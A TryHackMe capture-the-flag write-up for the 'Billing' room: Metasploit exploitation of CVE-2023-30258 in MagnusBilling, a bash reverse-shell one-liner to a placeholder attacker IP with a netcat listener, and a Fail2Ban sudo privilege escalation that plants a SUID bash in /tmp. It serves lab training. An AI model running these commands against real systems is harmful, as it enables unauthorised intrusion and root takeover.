# TryHackMe — Billing | Write-up

Hi there!

In this write-up, we'll go through the **Billing** room on TryHackMe, where we'll explore an unauthenticated RCE vulnerability and a Linux privilege escalation technique.

**Room:** [Billing - TryHackMe](https://tryhackme.com/room/billing)

### Requirements

- Basic knowledge of the Metasploit Framework.
- Basic knowledge of Linux and `sudo` privileges.
- Some understanding of Linux privilege escalation.

Let's get started!

## 1. Reconnaissance

As usual, we start with reconnaissance. I used Nmap to scan the target and identify any interesting open ports and running services.

```bash
nmap -sC -sV -T4 -oN scan.txt <TARGET-IP>
```

Here are the results:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u6
80/tcp   open  http    Apache httpd 2.4.62 ((Debian))
| http-robots.txt: 1 disallowed entry
|_/mbilling/
| http-title: MagnusBilling
|_Requested resource was http://<TARGET-IP>/mbilling/
3306/tcp open  mysql   MariaDB 10.3.23 or earlier
```

I also tried some basic directory enumeration using Gobuster, but nothing particularly interesting showed up.

After spending some time looking around, I decided to search for the HTTP title on Google.

That's when I discovered that **MagnusBilling** is actually an open-source VoIP billing platform.

So, naturally, I started looking for known vulnerabilities affecting it, especially vulnerabilities that could lead to Remote Code Execution (RCE).

And I found something interesting:

**CVE-2023-30258 — MagnusBilling Unauthenticated Remote Code Execution.**

This vulnerability allows an unauthenticated attacker to execute arbitrary commands on the target system.

Even better, there is an existing Metasploit module that automates the exploitation process.

## 2. Initial Access — Exploiting CVE-2023-30258

First, we need the Metasploit Framework.

Start it using:

```bash
msfconsole
```

I found the exploitation module in the Rapid7 documentation:

[Metasploit Module — MagnusBilling Unauthenticated RCE](https://www.rapid7.com/db/modules/exploit/linux/http/magnusbilling_unauth_rce_cve_2023_30258/)

We can use the following commands:

```text
msf6 > use exploit/linux/http/magnusbilling/unauth_rce_cve_2023_30258

msf6 exploit(...) > set RHOSTS <TARGET-IP>

msf6 exploit(...) > set LHOST <YOUR-OVPN-IP>

msf6 exploit(...) > exploit
```

**Note:**  Your VPN IP is the IP address of your TryHackMe VPN interface.

Wait for the framework to execute the exploit.

If everything goes well, we should get a Meterpreter session!

Now, type:

```text
help
```

You'll notice that Meterpreter provides a `shell` command, which allows us to interact with the target through a system shell and execute Linux commands.

### Getting the user flag

To locate the user flag, we can use:

```bash
find / -name "user.txt" 2>/dev/null
```

This searches the filesystem for a file named `user.txt` while redirecting permission errors to `/dev/null`.

Once you find its location, read the file:

```bash
cat /path/to/user.txt
```

And there we go! We have our first flag.

### Getting a cleaner shell

Working directly through the Meterpreter shell isn't always the most comfortable experience.

So, I decided to establish a reverse shell to get a more convenient interactive terminal.

On your attacking machine, open another terminal and start a Netcat listener:

```bash
nc -lvnp <PORT>
```

Then, execute the reverse shell command on the target:

```bash
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'
```

Make sure to replace the placeholders with your actual  VPN IP and listening port.

You should now have an interactive shell on your attacking machine.

## 3. Privilege Escalation — Fail2Ban

Now it's time to get root access!

As usual, one of the first things to check when looking for Linux privilege escalation opportunities is our `sudo` permissions.

Let's run:

```bash
sudo -l
```

And we notice something interesting:

We are allowed to execute:

```text
/usr/bin/fail2ban-client
```

with root privileges.

### What is Fail2Ban?

Fail2Ban is a security tool designed to protect systems against brute-force attacks.

It monitors log files, such as `/var/log/auth.log`, and detects repeated failed authentication attempts. When an IP address triggers a configured rule, Fail2Ban can automatically ban it using firewall rules.

You can learn more about this privilege escalation technique here:

[Exploiting Fail2Ban and Getting a Root Shell — Juggernaut Security](https://juggernaut-sec.com/fail2ban-lpe/#Exploiting_Fail2Ban_and_Getting_a_Root_Shell)

### Exploitation idea

The interesting part here is that we don't have write permissions on the original `/etc/fail2ban/` directory.

However, we can create our own configuration directory under `/tmp` and use the permitted `fail2ban-client` command to interact with it.

The idea is to create a custom Fail2Ban action that executes a script when the jail starts.

Since the Fail2Ban daemon executes its actions with its own privileges, a root-running daemon can execute our custom action with root privileges.

### Step 1 — Copy the configuration

First, copy the existing Fail2Ban configuration into `/tmp`:

```bash
rsync -av /etc/fail2ban/ /tmp/fail2ban/
```

### Step 2 — Create the script

Now, create a script that copies Bash and sets the SUID permission on the copied binary:

```bash
cat > /tmp/script <<EOF
#!/bin/sh
cp /bin/bash /tmp/bash
chmod 755 /tmp/bash
chmod u+s /tmp/bash
EOF

chmod +x /tmp/script
```

### Step 3 — Create a custom Fail2Ban action

Create a custom action configuration:

```bash
cat > /tmp/fail2ban/action.d/custom-start-command.conf <<EOF
[Definition]
actionstart = /tmp/script
EOF
```

This defines an `actionstart` command that executes our script when the action is started.

### Step 4 — Create a custom jail

Add a new jail to the copied configuration:

```bash
cat >> /tmp/fail2ban/jail.local <<EOF
[my-custom-jail]
enabled = true
action = custom-start-command
EOF
```

We also need a filter configuration for our custom jail:

```bash
cat > /tmp/fail2ban/filter.d/my-custom-jail.conf <<EOF
[Definition]
EOF
```

### Step 5 — Restart Fail2Ban

Now, use the allowed `fail2ban-client` command with our custom configuration directory:

```bash
sudo fail2ban-client -c /tmp/fail2ban/ -v restart
```

If the configuration is loaded successfully and the custom action is executed, our script should run with the privileges of the Fail2Ban daemon.

### Understanding what happened

Let's break down the idea:

1. We copied the original Fail2Ban configuration into `/tmp/fail2ban/` because we couldn't modify `/etc/fail2ban/`.
2. We created a script that copies `/bin/bash` into `/tmp/bash`.
3. The script changes the permissions of the copied Bash binary and enables its SUID bit.
4. We configured a custom Fail2Ban action to execute our script when the action starts.
5. We used our permitted `fail2ban-client` command to restart Fail2Ban with the custom configuration.

The important detail is that **Fail2Ban actions are executed by the daemon, which normally runs as root**.

This is what makes the privilege escalation possible.

### Step 6 — Getting root

Finally, execute the copied Bash binary with the `-p` option:

```bash
/tmp/bash -p
```

The `-p` option tells Bash to preserve its effective privileges rather than dropping them.

Check your current privileges:

```bash
whoami
```

And there we go!

We have successfully escalated our privileges to root.

The final flag is located at:

```bash
/root/root.txt
```

Read it:

```bash
cat /root/root.txt
```

And that's it! Two flags collected.

---

## Conclusion

This was a nice room that allowed us to practise two important things:

- Identifying and exploiting a known vulnerability (CVE-2023-30258) using Metasploit.
- Understanding how misconfigured `sudo` permissions can lead to Linux privilege escalation through Fail2Ban.

I hope you found this write-up helpful!

See you in the next one!
